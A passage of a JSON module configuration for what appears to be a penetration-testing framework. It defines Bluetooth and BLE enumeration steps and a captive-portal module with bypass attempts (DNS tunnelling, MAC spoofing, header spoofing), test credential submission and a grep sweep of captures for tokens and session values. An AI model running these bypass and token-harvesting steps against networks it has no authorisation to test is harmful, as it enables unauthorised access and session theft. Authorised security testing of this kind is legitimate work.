          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Bt Evidence Hash",
          "label": "Bt Evidence Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_bt_evidence_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/bt/btmon.log"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Bt Report Build",
          "label": "Bt Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_bt_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "bt_report.py",
            "--in",
            "{artifacts}/bt/devices.txt",
            "--out",
            "{artifacts}/bt_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.iot-ble-sweep",
      "phase": "wireless",
      "label": "IOT BLE SWEEP",
      "summary": "BLE device scanning and GATT characteristic enumeration",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "hci0"
        },
        {
          "key": "bleaddr",
          "type": "mac",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "Lescan Sweep",
          "label": "Lescan Sweep",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_lescan_sweep_bluetoothctl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "bluetoothctl",
          "args": [
            "lescan",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Lename Lookup",
          "label": "Lename Lookup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_lename_lookup_bluetoothctl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "bluetoothctl",
          "args": [
            "lename",
            "{bleaddr}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ble Scan On",
          "label": "Ble Scan On",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_ble_scan_on_bluetoothctl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "bluetoothctl",
          "args": [
            "scan",
            "on"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ble Connect Target",
          "label": "Ble Connect Target",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_ble_connect_target_bluetoothctl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "bluetoothctl",
          "args": [
            "connect",
            "{bleaddr}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Gatt Primary Services",
          "label": "Gatt Primary Services",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_gatt_primary_services_btgatt_client.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "btgatt-client",
          "args": [
            "-b",
            "{bleaddr}",
            "--primary"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Gatt Chars Enumerate",
          "label": "Gatt Chars Enumerate",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_gatt_chars_enumerate_btgatt_client.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "btgatt-client",
          "args": [
            "-b",
            "{bleaddr}",
            "--characteristics"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Gatt Char Read",
          "label": "Gatt Char Read",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_gatt_char_read_btgatt_client.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "btgatt-client",
          "args": [
            "-b",
            "{bleaddr}",
            "--char-read-uuid=00002a00-0000-1000-8000-00805f9b34fb"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ble Traffic Monitor",
          "label": "Ble Traffic Monitor",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_ble_traffic_monitor_btmon.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "btmon",
          "args": [
            "-w",
            "{artifacts}/ble/btmon.log"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Adv Data Extract",
          "label": "Adv Data Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_adv_data_extract_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/ble/ble.pcap",
            "-Y",
            "btcommon.eir_ad.entry.device_name",
            "-T",
            "fields",
            "-e",
            "btcommon.eir_ad.entry.device_name"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ibeacon Marker Hunt",
          "label": "Ibeacon Marker Hunt",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_ibeacon_marker_hunt_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-oE",
            "4c00[0-9a-f]+",
            "{artifacts}/ble/btmon.log"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Uart Service Marker",
          "label": "Uart Service Marker",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_uart_service_marker_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-iE",
            "6e400001|nordic|uart",
            "{artifacts}/ble/gatt.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ble Adv Parse",
          "label": "Ble Adv Parse",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_ble_adv_parse_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "ble_parse.py",
            "--in",
            "{artifacts}/ble/btmon.log",
            "--out",
            "{artifacts}/ble/devices.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ble Device Dedup",
          "label": "Ble Device Dedup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_ble_device_dedup_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/ble/devices.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ble Device Count",
          "label": "Ble Device Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_ble_device_count_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/ble/devices.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ble Capture Verify",
          "label": "Ble Capture Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_ble_capture_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/ble/ble.pcap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ble Evidence Hash",
          "label": "Ble Evidence Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_ble_evidence_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/ble/devices.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ble Report Build",
          "label": "Ble Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_iot_ble_sweep_ble_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bleaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bleaddr"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "ble_report.py",
            "--in",
            "{artifacts}/ble/devices.json",
            "--out",
            "{artifacts}/ble_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.captive-portal",
      "phase": "wireless",
      "label": "CAPTIVE PORTAL",
      "summary": "Captive portal bypass and credential capture testing",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "url",
          "type": "url",
          "required": true
        },
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0"
        },
        {
          "key": "domain",
          "type": "domain",
          "required": false
        },
        {
          "key": "portal_dns",
          "type": "domain",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "Portal Redirect Probe",
          "label": "Portal Redirect Probe",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_portal_redirect_probe_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-o",
            "/dev/null",
            "-w",
            "%{http_code} %{redirect_url}",
            "http://{url}/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Portal Http Probe",
          "label": "Portal Http Probe",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_portal_http_probe_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "http://{url}/status"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dns Tunnel Probe",
          "label": "Dns Tunnel Probe",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_dns_tunnel_probe_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "http://{url}/?dns=ts123.{domain}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Preauth Dns Bypass Test",
          "label": "Preauth Dns Bypass Test",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_preauth_dns_bypass_test_dig.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "dig",
          "args": [
            "@{portal_dns}",
            "tstest.{domain}",
            "+short"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Mac Rotation Bypass",
          "label": "Mac Rotation Bypass",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_mac_rotation_bypass_python3.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "mac_rotate.py",
            "--iface",
            "{iface}",
            "--count",
            "3"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Manual Mac Spoof",
          "label": "Manual Mac Spoof",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_manual_mac_spoof_macchanger.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "macchanger",
          "args": [
            "-r",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Post Cred Test Submit",
          "label": "Post Cred Test Submit",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_post_cred_test_submit_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "http://{url}/login",
            "-d",
            "user=tsuser&pass=tsprobe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Header Bypass Probe",
          "label": "Header Bypass Probe",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_header_bypass_probe_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-H",
            "X-Forwarded-For: 10.0.0.1",
            "http://{url}/internet"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dns Tunnel Client Probe",
          "label": "Dns Tunnel Client Probe",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_dns_tunnel_client_probe_python3.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "dns_tunnel.py",
            "--server",
            "{portal_dns}",
            "--domain",
            "{domain}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Portal Traffic Capture",
          "label": "Portal Traffic Capture",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_portal_traffic_capture_tcpdump.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "tcpdump",
          "args": [
            "-i",
            "{iface}",
            "-nn",
            "-w",
            "{artifacts}/portal/portal.pcap",
            "-c",
            "1000"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Redirect 302 Extract",
          "label": "Redirect 302 Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_redirect_302_extract_tshark.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/portal/portal.pcap",
            "-Y",
            "http.response.code==302",
            "-T",
            "fields",
            "-e",
            "http.location"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Portal Token Sweep",
          "label": "Portal Token Sweep",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_portal_token_sweep_grep.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-rnoiE",
            "(token|session|auth)[=:][a-z0-9]+",
            "{artifacts}/portal/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Portal Cap Verify",
          "label": "Portal Cap Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_portal_cap_verify_file.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/portal/portal.pcap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Portal Evidence Hash",
          "label": "Portal Evidence Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_portal_evidence_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/portal/portal.pcap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Bypass Attempt Count",
          "label": "Bypass Attempt Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_bypass_attempt_count_wc.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/portal/attempts.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Portal Report Build",
          "label": "Portal Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_portal_report_build_python3.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
